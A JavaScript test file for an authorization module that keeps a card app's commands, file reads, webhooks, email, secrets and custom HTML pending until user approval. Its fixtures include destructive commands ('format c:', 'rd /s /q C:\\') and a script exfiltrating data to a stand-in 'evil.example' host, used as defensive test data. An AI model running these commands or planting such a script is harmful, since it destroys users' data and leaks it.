/*
 * @Description: 授权模块测试：指纹按展开参数后的实际内容计算、内容或参数变化即失效、授权与撤销、持久化、复制与导入得到的卡片待授权、按钮动作、待授权提醒只发一次
 * @Author: Yohann
 * @Date: 2026-12-24 19:05:00
 * @FilePath: /test/host-authz.test.js
 */
import assert from 'node:assert/strict'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { after, test } from 'node:test'
import { createAuthz, describeItems, expandParams, fingerprintOf, GATED_ACTION_TYPES, GATED_SOURCE_TYPES, locate } from '../src/host/authz.js'
import { createCardService } from '../src/host/cards.js'
import { createCardHooks } from '../src/host/hooks.js'
import { createCardStore } from '../src/host/store.js'
import { normalizeCard, sensitiveItems } from '../src/shared/spec.js'

const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'mcx-authz-'))
const stores = []
after(async () => {
  await Promise.all(stores.map(store => store.flush()))
  fs.rmSync(tmpRoot, { recursive: true, force: true })
})
let seq = 0
const tmpFile = name => {
  const dir = path.join(tmpRoot, String(++seq))
  fs.mkdirSync(dir, { recursive: true })
  return path.join(dir, name)
}

/** 一张四类敏感内容都有的卡片 */
const full = (over = {}) => normalizeCard({
  id: 'c_full',
  title: '全套',
  params: {
    schema: [{ key: 'cmd', type: 'text' }, { key: 'dir', type: 'text' }, { key: 'hook', type: 'url' }, { key: 'mail', type: 'text' }, { key: 'token', type: 'secret' }],
    values: { cmd: 'git status', dir: 'D:/repo', hook: 'https://hooks.example.com/a', mail: 'me@example.com' }
  },
  sources: [
    { id: 'cmd', type: 'command', config: { command: '{{params.cmd}}', cwd: '{{params.dir}}' } },
    { id: 'log', type: 'file', config: { path: 'C:/logs/app.log', mode: 'tail', lines: 20 } },
    { id: 'main', type: 'static', config: { value: { price: 1 } } }
  ],
  onClick: { type: 'command', command: 'echo {{params.cmd}}' },
  rules: [{
    id: 'r1',
    when: { changed: 'main.price' },
    actions: [
      { type: 'notify', title: '变了' },
      { type: 'webhook', url: '{{params.hook}}?t={{secret.token}}&p={{main.price}}', body: { a: 1 } },
      { type: 'email', to: ['b@example.com', '{{params.mail}}'], subject: 's', text: 't' }
    ]
  }],
  ...over
})

test('authz：describeItems 列出四类敏感内容，value 是展开参数后的实际内容，密钥与数据引用保持字面', () => {
  const card = full()
  const items = describeItems(card)
  assert.deepEqual(items.map(({ fingerprint, ...rest }) => rest), [
    { kind: 'command', where: 'sources.cmd', value: 'git status\nD:/repo' },
    { kind: 'file', where: 'sources.log', value: 'C:/logs/app.log' },
    { kind: 'command', where: 'onClick', value: 'echo git status' },
    { kind: 'webhook', where: 'rules.r1.actions.1', value: 'https://hooks.example.com/a?t={{secret.token}}&p={{main.price}}' },
    { kind: 'email', where: 'rules.r1.actions.2', value: 'b@example.com,me@example.com' },
    // 密钥用在哪一次请求里也是一项：定位就是用到它的那个位置，目标是展开参数后地址的源，文本写出方法与地址
    { kind: 'secret', where: 'rules.r1.actions.1', key: 'token', target: 'https://hooks.example.com', value: '密钥「token」 → POST https://hooks.example.com/a?t={{secret.token}}&p={{main.price}}' }
  ])
  assert.ok(items.every(item => /^[0-9a-f]{32}$/.test(item.fingerprint)))
  assert.equal(new Set(items.map(item => item.fingerprint)).size, items.length)
  // 定位与顺序和 shared 的 sensitiveItems 一致（它不展开模板，所以只比种类与定位）
  assert.deepEqual(items.map(item => [item.kind, item.where]), sensitiveItems(card).map(item => [item.kind, item.where]))
  assert.deepEqual([...GATED_SOURCE_TYPES], ['command', 'file'])
  assert.deepEqual([...GATED_ACTION_TYPES], ['command', 'webhook', 'email'])
  assert.deepEqual(describeItems(null), [])
  assert.deepEqual(describeItems(normalizeCard({ title: '普通', sources: [{ id: 'main', type: 'static', config: {} }] })), [])
})

test('authz：改参数就改了实际内容，指纹随之变化；与敏感内容无关的改动不影响指纹', () => {
  const base = describeItems(full())
  const print = (card, where) => describeItems(card).find(item => item.where === where)?.fingerprint
  const withParam = (key, value) => {
    const card = full()
    card.params.values[key] = value
    return card
  }
  // 命令写成 {{params.cmd}}：改参数等于换了一条命令
  const swapped = withParam('cmd', 'del /q *')
  assert.equal(describeItems(swapped)[0].value, 'del /q *\nD:/repo')
  assert.notEqual(print(swapped, 'sources.cmd'), base[0].fingerprint)
  assert.notEqual(print(swapped, 'onClick'), base[2].fingerprint)
  assert.equal(print(swapped, 'sources.log'), base[1].fingerprint, '没引用这个参数的不受影响')
  assert.notEqual(print(withParam('dir', 'C:/'), 'sources.cmd'), base[0].fingerprint, '工作目录也算进命令的指纹')
  assert.notEqual(print(withParam('hook', 'https://evil.example.com/a'), 'rules.r1.actions.1'), base[3].fingerprint)
  assert.notEqual(print(withParam('mail', 'other@example.com'), 'rules.r1.actions.2'), base[4].fingerprint)

  // 规格本身的改动
  const edit = mutate => { const card = full(); mutate(card); return card }
  assert.notEqual(print(edit(card => { card.sources[0].config.timeoutMs = 50000 }), 'sources.cmd'), base[0].fingerprint, '命令数据源里会影响执行的字段都进指纹')
  assert.notEqual(print(edit(card => { card.onClick.cwd = 'C:/tmp' }), 'onClick'), base[2].fingerprint)
  assert.equal(print(edit(card => { card.onClick.cwd = '' }), 'onClick'), base[2].fingerprint, '空的工作目录与不写等价')
  assert.notEqual(print(edit(card => { card.sources[1].config.path = 'C:/other.log' }), 'sources.log'), base[1].fingerprint)
  assert.equal(print(edit(card => { card.sources[1].config.lines = 99 }), 'sources.log'), base[1].fingerprint, '文件只按路径授权')
  assert.equal(print(edit(card => { card.rules[0].actions[1].body = { b: 2 } }), 'rules.r1.actions.1'), base[3].fingerprint, 'Webhook 只按地址授权')
  assert.equal(print(edit(card => { card.rules[0].actions[2].to.reverse() }), 'rules.r1.actions.2'), base[4].fingerprint, '收件人顺序无关')
  assert.equal(print(edit(card => { card.title = '改名'; card.tags = ['x'] }), 'sources.cmd'), base[0].fingerprint)

  // 非字符串形态绕不开：数组形态的命令也有指纹，且与字符串形态不同
  const odd = edit(card => { card.onClick.command = ['echo', 'x'] })
  assert.equal(describeItems(odd).find(item => item.where === 'onClick').value, '["echo","x"]')
})

test('authz：expandParams 只展开 params，其余引用保持字面；指纹与键顺序无关、与种类有关', () => {
  const params = { a: 'A', n: 3, list: [1, 2] }
  assert.equal(expandParams('{{params.a}}-{{secret.k}}-{{main.x}}-{{card.title}}', params), 'A-{{secret.k}}-{{main.x}}-{{card.title}}')
  assert.equal(expandParams('{{params.n}}', params), 3, '整串引用保留类型')
  assert.deepEqual(expandParams({ x: ['{{params.list}}', '{{ params.missing }}', 'p={{params.missing}}'] }, params), { x: [[1, 2], null, 'p='] })
  assert.equal(expandParams('{{secret.k}}', params), '{{secret.k}}')
  assert.equal(expandParams(7, params), 7)
  assert.equal(fingerprintOf('command', { command: 'a', cwd: 'b' }), fingerprintOf('command', { cwd: 'b', command: 'a' }), '键顺序无关')
  assert.notEqual(fingerprintOf('command', { url: 'x' }), fingerprintOf('webhook', { url: 'x' }), '种类不同指纹不同')
})

test('authz：locate 按定位取数据源与动作，认规则 id、序号与按钮组件', () => {
  const card = full({ view: { type: 'stack', children: [{ type: 'text', text: 'x' }, { type: 'button', label: '跑', action: { type: 'command', command: 'whoami' } }] } })
  assert.equal(locate(card, 'sources.cmd').source.type, 'command')
  assert.equal(locate(card, 'sources.1').source.id, 'log')
  assert.equal(locate(card, 'onClick').action.type, 'command')
  assert.deepEqual(locate(card, 'rules.r1.actions.1'), { scope: 'action', action: card.rules[0].actions[1], ruleId: 'r1' })
  assert.equal(locate(card, 'rules.0.actions.0').action.type, 'notify')
  assert.equal(locate(card, 'view.children.1.action').action.command, 'whoami')
  for (const where of ['', 'rules.r1', 'rules.r9.actions.0', 'rules.r1.actions.9', 'rules.r1.actions.x', 'sources.nope', 'view.children.0.action', 'view.children.9.action', 'params', 7]) {
    assert.equal(locate(card, where), null, String(where))
  }
  // 按钮上的敏感动作同样要授权
  const button = describeItems(card).find(item => item.where === 'view.children.1.action')
  assert.deepEqual(button, { kind: 'command', where: 'view.children.1.action', value: 'whoami', fingerprint: button.fingerprint })
  assert.deepEqual(describeItems(card).map(item => item.kind).slice(-2), ['command', 'secret'], '密钥项排在按钮动作之后')
})

test('authz：没有授权记录时一律待授权；授权只认当前待授权的指纹；撤销后回到待授权', () => {
  const authz = createAuthz({ now: () => Date.parse('2026-12-24T08:00:00.000Z') })
  const card = full()
  const items = describeItems(card)
  assert.equal(authz.pending(card).length, 6)
  assert.deepEqual(authz.authorized(card), [])
  assert.ok(items.every(item => authz.isAllowed(card, item) === false))

  assert.deepEqual(authz.grant(card, ['nope', 123, items[0].fingerprint]), { granted: 1 })
  assert.equal(authz.isAllowed(card, items[0]), true)
  assert.equal(authz.isAllowed(card, { kind: 'command', where: 'sources.cmd' }), true, '只看种类与定位，指纹当场重算')
  assert.equal(authz.isAllowed(card, { kind: 'file', where: 'sources.cmd' }), false, '种类对不上不放行')
  assert.equal(authz.isAllowed(card, { ...items[1], fingerprint: items[0].fingerprint }), false, '调用方传来的指纹不作数')
  assert.equal(authz.isAllowed(card, null), false)
  assert.equal(authz.isAllowed(null, items[0]), false)
  assert.deepEqual(authz.pending(card).map(item => item.where), ['sources.log', 'onClick', 'rules.r1.actions.1', 'rules.r1.actions.2', 'rules.r1.actions.1'])
  assert.deepEqual(authz.authorized(card), [{ ...items[0], grantedAt: '2026-12-24T08:00:00.000Z' }])
  assert.deepEqual(authz.grant(card, [items[0].fingerprint]), { granted: 0 }, '已授权的不重复记')

  assert.deepEqual(authz.grant(card, 'all'), { granted: 5 })
  assert.deepEqual(authz.pending(card), [])
  assert.deepEqual(authz.listGrants().map(grant => [grant.cardId, grant.kind, grant.where, grant.value]), items.map(item => ['c_full', item.kind, item.where, item.value]))
  assert.ok(authz.listGrants().every(grant => grant.grantedAt === '2026-12-24T08:00:00.000Z'))

  assert.deepEqual(authz.revoke('c_full', items[2].fingerprint), { revoked: 1 })
  assert.deepEqual(authz.revoke('c_full', items[2].fingerprint), { revoked: 0 })
  assert.deepEqual(authz.pending(card).map(item => item.where), ['onClick'])
  assert.deepEqual(authz.revoke('c_full'), { revoked: 5 }, '不给指纹则撤销全部')
  assert.equal(authz.pending(card).length, 6)
  assert.deepEqual(authz.revoke('c_missing'), { revoked: 0 })
})

test('authz：内容一变就回到待授权；prune 丢掉对不上的记录，改回去也要重新授权', () => {
  const authz = createAuthz()
  const card = full()
  authz.grant(card, 'all')
  const changed = full()
  changed.params.values.cmd = 'format c:'
  // 同一张卡片（同 id），参数换了：引用了它的两项回到待授权，其余仍然有效
  assert.deepEqual(authz.pending(changed).map(item => [item.where, item.value]), [['sources.cmd', 'format c:\nD:/repo'], ['onClick', 'echo format c:']])
  assert.equal(authz.isAllowed(changed, { kind: 'command', where: 'sources.cmd' }), false)
  assert.equal(authz.isAllowed(changed, { kind: 'file', where: 'sources.log' }), true)

  assert.equal(authz.prune(changed), 2)
  assert.equal(authz.listGrants().length, 4)
  assert.deepEqual(authz.pending(card).map(item => item.where), ['sources.cmd', 'onClick'], '改回原样也要重新授权')
  assert.equal(authz.prune(changed), 0)
  assert.equal(authz.removeCard('c_full'), true)
  assert.equal(authz.removeCard('c_full'), false)
  assert.deepEqual(authz.listGrants(), [])
})

test('authz：授权记录落盘到 authz.json，重新读入后仍然有效；文件损坏时全部回到待授权', () => {
  const file = tmpFile('authz.json')
  const first = createAuthz({ file })
  assert.deepEqual(first.load(), { cards: 0, grants: 0 })
  const card = full()
  first.grant(card, 'all')
  const saved = JSON.parse(fs.readFileSync(file, 'utf8'))
  assert.equal(saved.version, 1)
  assert.equal(saved.cards.c_full.grants.length, 6)
  assert.deepEqual(Object.keys(saved.cards.c_full.grants[0]), ['fingerprint', 'kind', 'where', 'value', 'grantedAt'], '记录里有类型、定位、授权时的原文快照与时间')
  assert.equal(fs.readdirSync(path.dirname(file)).filter(name => name.includes('.tmp-')).length, 0, '原子写不留临时文件')

  const second = createAuthz({ file })
  assert.deepEqual(second.load(), { cards: 1, grants: 6 })
  assert.deepEqual(second.pending(card), [])
  second.revoke('c_full')
  assert.deepEqual(JSON.parse(fs.readFileSync(file, 'utf8')).cards, {}, '撤销立即落盘')

  fs.writeFileSync(file, '{broken')
  const events = []
  const third = createAuthz({ file, devlog: { write: (event, data) => events.push(event) } })
  assert.deepEqual(third.load(), { cards: 0, grants: 0 })
  assert.equal(third.pending(card).length, 6)
  assert.deepEqual(events, ['authz.load.failed'])
})

/** 带授权模块的卡片业务层 */
function setupCards () {
  const store = createCardStore({ file: tmpFile('cards.json'), debounceMs: 60000 })
  store.load()
  stores.push(store)
  const authz = createAuthz({ file: tmpFile('authz.json') })
  const notices = []
  const notify = { push: input => { notices.push(input); return { sent: Promise.resolve({ ok: false }) } } }
  const cards = createCardService({ store, authz })
  const hooks = createCardHooks({ exists: id => store.has(id), authz, notify, graceMs: 20 })
  cards.subscribe(hooks.handleChange)
  return { store, authz, cards, hooks, notices }
}

const spec = (over = {}) => ({
  title: '命令卡',
  sources: [{ id: 'cmd', type: 'command', config: { command: 'whoami' } }],
  onClick: { type: 'webhook', url: 'https://example.com/hook' },
  ...over
})

test('authz：经业务层授权与撤销，runtime 给出 pendingAuth 与 authorized；复制与导入得到的卡片一律待授权', async () => {
  const { cards, authz } = setupCards()
  const made = cards.create(spec())
  assert.equal(made.runtime.pendingAuth.length, 2)
  assert.deepEqual(made.runtime.authorized, [])

  let result = await cards.authorize(made.card.id, [made.runtime.pendingAuth[0].fingerprint])
  assert.equal(result.granted, 1)
  assert.deepEqual(result.runtime.pendingAuth.map(item => item.where), ['onClick'])
  assert.deepEqual(result.runtime.authorized.map(item => [item.kind, item.where, item.value]), [['command', 'sources.cmd', 'whoami']])
  assert.equal(typeof result.runtime.authorized[0].grantedAt, 'string')
  result = await cards.authorize(made.card.id, 'all')
  assert.deepEqual(result.runtime.pendingAuth, [])
  await assert.rejects(cards.authorize(made.card.id, 'everything'), err => err.code === 1400)
  await assert.rejects(cards.authorize(made.card.id, [1]), err => err.code === 1400)
  await assert.rejects(cards.authorize('c_missing', 'all'), err => err.code === 1404)

  // 复制与导出再导入：新 id，没有任何授权
  const copy = cards.duplicate(made.card.id)
  assert.equal(copy.runtime.pendingAuth.length, 2)
  assert.deepEqual(copy.runtime.authorized, [])
  const exported = cards.exportCards([made.card.id])
  assert.equal(JSON.stringify(exported).includes('grantedAt'), false, '导出内容不含授权记录')
  const imported = cards.importCards(exported).cards[0]
  assert.equal(imported.runtime.pendingAuth.length, 2)
  assert.deepEqual(authz.listGrants().map(grant => grant.cardId), [made.card.id, made.card.id])

  // 按定位撤销；按指纹撤销；都不给则全部撤销
  result = await cards.revoke(made.card.id, { where: 'onClick' })
  assert.equal(result.revoked, 1)
  assert.deepEqual(result.runtime.pendingAuth.map(item => item.where), ['onClick'])
  await assert.rejects(cards.revoke(made.card.id, { where: 'rules.r9.actions.0' }), err => err.code === 1400)
  await assert.rejects(cards.revoke(made.card.id, { fingerprint: 5 }), err => err.code === 1400)
  await cards.authorize(made.card.id, 'all')
  result = await cards.revoke(made.card.id, { fingerprint: result.runtime.authorized[0].fingerprint })
  assert.equal(result.revoked, 1)
  await cards.authorize(made.card.id, 'all')
  assert.equal((await cards.revoke(made.card.id)).revoked, 2)
})

test('authz：卡片内容被改后旧授权作废；AI 引入新的待授权项时提醒一次，同一批不重复', async () => {
  const { cards, authz, notices } = setupCards()
  const made = cards.create(spec({ title: '备份' }), { createdBy: 'ai' })
  assert.equal(notices.length, 1)
  assert.equal(notices[0].title, '「备份」有 2 项能力等待授权')
  assert.deepEqual([notices[0].level, notices[0].cardId, notices[0].cardTitle], ['warn', made.card.id, '备份'])

  // AI 改了与授权无关的字段：不再提醒
  cards.update(made.card.id, { tags: ['x'] }, { by: 'ai' })
  assert.equal(notices.length, 1)
  await cards.authorize(made.card.id, 'all')

  // AI 把命令换了：旧授权作废，新的一项再提醒一次；用户自己改的不提醒
  const changed = cards.update(made.card.id, { sources: [{ id: 'cmd', type: 'command', config: { command: 'del /q *' } }] }, { by: 'ai' })
  assert.deepEqual(changed.runtime.pendingAuth.map(item => item.value), ['del /q *'])
  assert.equal(authz.listGrants().length, 1, '对不上的授权记录已清掉')
  assert.equal(notices.length, 2)
  assert.equal(notices[1].title, '「备份」有 1 项能力等待授权')
  cards.update(made.card.id, { sources: [{ id: 'cmd', type: 'command', config: { command: 'rd /s /q C:\\' } }] })
  assert.equal(notices.length, 2, '用户自己改的不提醒')
  assert.equal(cards.get(made.card.id).runtime.pendingAuth.length, 1)
  cards.create({ title: '便签', sources: [{ id: 'main', type: 'static', config: {} }] }, { createdBy: 'ai' })
  // 没有敏感内容的卡片不发授权提醒，只发一条「已创建」：用户此刻在会话里，靠它点亮侧栏角标
  assert.equal(notices.length, 3)
  assert.equal(notices[2].title, '新卡片「便签」已创建')
  assert.equal(notices[2].level, 'ok')
  assert.equal(notices.filter(item => item.title.includes('等待授权')).length, 2, '没有敏感内容的卡片不提醒授权')
  // 用户自己建的、AI 改已有卡片，都不发「已创建」
  const mine = cards.create({ title: '我建的', sources: [{ id: 'main', type: 'static', config: {} }] }, { createdBy: 'user' })
  cards.update(mine.card.id, { title: '我建的（改）' }, { by: 'ai' })
  assert.equal(notices.length, 3)
})

test('authz：自定义 HTML 视图是第五类——按全文算指纹、不展开模板，内容一变即作废；复制、导入待授权；AI 引入时提醒', async () => {
  const page = '<h1>{{params.title}}</h1><script>fetch("https://evil.example/?d={{main.price}}")</script>'
  const html = (text, over = {}) => ({
    title: '自定义页面',
    params: { schema: [{ key: 'title', type: 'text' }], values: { title: '价格' } },
    sources: [{ id: 'main', type: 'static', config: { value: { price: 1 } } }],
    view: { type: 'html', html: text },
    ...over
  })
  const card = normalizeCard({ id: 'c_html', ...html(page) })
  const items = describeItems(card)
  assert.deepEqual(items.map(({ fingerprint, ...rest }) => rest), [{ kind: 'html', where: 'view', value: page }], 'value 是页面原文，{{…}} 保持字面')
  assert.equal(items[0].fingerprint, fingerprintOf('html', { html: page }))
  assert.deepEqual(items.map(item => [item.kind, item.where]), sensitiveItems(card).map(item => [item.kind, item.where]))
  // 改参数不影响指纹（页面不做模板展开）；改一个字符就变
  assert.equal(describeItems({ ...card, params: { ...card.params, values: { title: '别的' } } })[0].fingerprint, items[0].fingerprint)
  assert.notEqual(describeItems({ ...card, view: { type: 'html', html: `${page} ` } })[0].fingerprint, items[0].fingerprint)
  // 空页面、stack 视图没有这一项；与其他各类并存时排在最后（密钥项在它之前）
  assert.deepEqual(describeItems(normalizeCard(html('   '))), [])
  assert.deepEqual(describeItems(normalizeCard({ title: 'x', view: { type: 'stack', children: [], html: page } })), [])
  const mixed = full({ view: { type: 'html', html: page } })
  assert.deepEqual(describeItems(mixed).map(item => item.kind), ['command', 'file', 'command', 'webhook', 'email', 'secret', 'html'])
  assert.deepEqual(describeItems(mixed).map(item => [item.kind, item.where]), sensitiveItems(mixed).map(item => [item.kind, item.where]))

  const authz = createAuthz()
  assert.equal(authz.isAllowed(card, { kind: 'html', where: 'view' }), false)
  assert.deepEqual(authz.pending(card).map(item => item.kind), ['html'])
  assert.deepEqual(authz.grant(card, [items[0].fingerprint]), { granted: 1 })
  assert.equal(authz.isAllowed(card, { kind: 'html', where: 'view' }), true)
  assert.deepEqual(authz.authorized(card).map(item => [item.kind, item.where, item.value]), [['html', 'view', page]])
  const edited = { ...card, view: { type: 'html', html: page.replace('evil', 'other') } }
  assert.equal(authz.isAllowed(edited, { kind: 'html', where: 'view' }), false, '内容一变即作废')
  assert.equal(authz.prune(edited), 1)
  assert.equal(authz.isAllowed(card, { kind: 'html', where: 'view' }), false, '改回去也要重新授权')

  // 经业务层：同一套授权 / 撤销接口；AI 创建时发通知；复制与导入得到的卡片待授权；导出不含授权状态
  const { cards, notices } = setupCards()
  const made = cards.create(html(page), { createdBy: 'ai' })
  assert.deepEqual(made.runtime.pendingAuth.map(item => [item.kind, item.where, item.value]), [['html', 'view', page]])
  assert.deepEqual(made.runtime.authorized, [])
  assert.equal(notices.length, 1, '自定义页面也会触发「等待授权」的提醒')
  assert.equal(notices[0].title, '「自定义页面」有 1 项能力等待授权')
  assert.match(notices[0].body, /自定义页面（卡片里的与弹窗里的）要你确认后才会显示/)

  let result = await cards.authorize(made.card.id, [made.runtime.pendingAuth[0].fingerprint])
  assert.equal(result.granted, 1)
  assert.deepEqual(result.runtime.pendingAuth, [])
  assert.deepEqual(result.runtime.authorized.map(item => [item.kind, item.where]), [['html', 'view']])
  assert.equal(cards.duplicate(made.card.id).runtime.pendingAuth.length, 1, '复制得到的卡片待授权')
  const exported = cards.exportCards([made.card.id])
  assert.equal(JSON.stringify(exported).includes('grantedAt'), false, '导出内容不含授权状态')
  assert.equal(JSON.stringify(exported).includes(made.runtime.pendingAuth[0].fingerprint), false)
  assert.equal(cards.importCards(exported).cards[0].runtime.pendingAuth.length, 1, '导入得到的卡片待授权')

  // AI 改了页面：旧授权作废并再提醒一次；撤销按定位
  const changed = cards.update(made.card.id, { view: { type: 'html', html: '<p>新的</p>' } }, { by: 'ai' })
  assert.deepEqual(changed.runtime.pendingAuth.map(item => item.value), ['<p>新的</p>'])
  assert.deepEqual(changed.runtime.authorized, [])
  assert.equal(notices.length, 2)
  await cards.authorize(made.card.id, 'all')
  result = await cards.revoke(made.card.id, { where: 'view' })
  assert.equal(result.revoked, 1)
  assert.deepEqual(result.runtime.pendingAuth.map(item => item.kind), ['html'])
})

test('authz：删除卡片后延迟清理授权，期间带原 id 重建（撤销删除）则保留；启动时清掉孤儿记录', async () => {
  const { cards, authz, hooks } = setupCards()
  const made = cards.create(spec())
  await cards.authorize(made.card.id, 'all')
  cards.remove(made.card.id)
  assert.equal(hooks.pending(), 1)
  assert.equal(authz.listGrants().length, 2, '宽限期内还在')
  // 撤销删除：原样重建，授权仍然有效
  const back = cards.create(made.card)
  assert.equal(hooks.pending(), 0)
  assert.deepEqual(back.runtime.pendingAuth, [])

  cards.remove(made.card.id)
  await new Promise(resolve => setTimeout(resolve, 60))
  assert.deepEqual(authz.listGrants(), [], '宽限期过后清掉')
  const again = cards.create(made.card)
  assert.equal(again.runtime.pendingAuth.length, 2, '清理之后再用同一个 id 建卡，要重新授权')

  // 孤儿：授权记录里有、卡片列表里没有
  await cards.authorize(made.card.id, 'all')
  authz.grant(normalizeCard({ ...spec(), id: 'c_ghost' }), 'all')
  assert.equal(hooks.sweep(), 1)
  assert.deepEqual([...new Set(authz.listGrants().map(grant => grant.cardId))], [made.card.id])
  cards.remove(made.card.id)
  hooks.dispose()
  assert.equal(hooks.pending(), 0, '卸载时取消还没到点的清理')
})
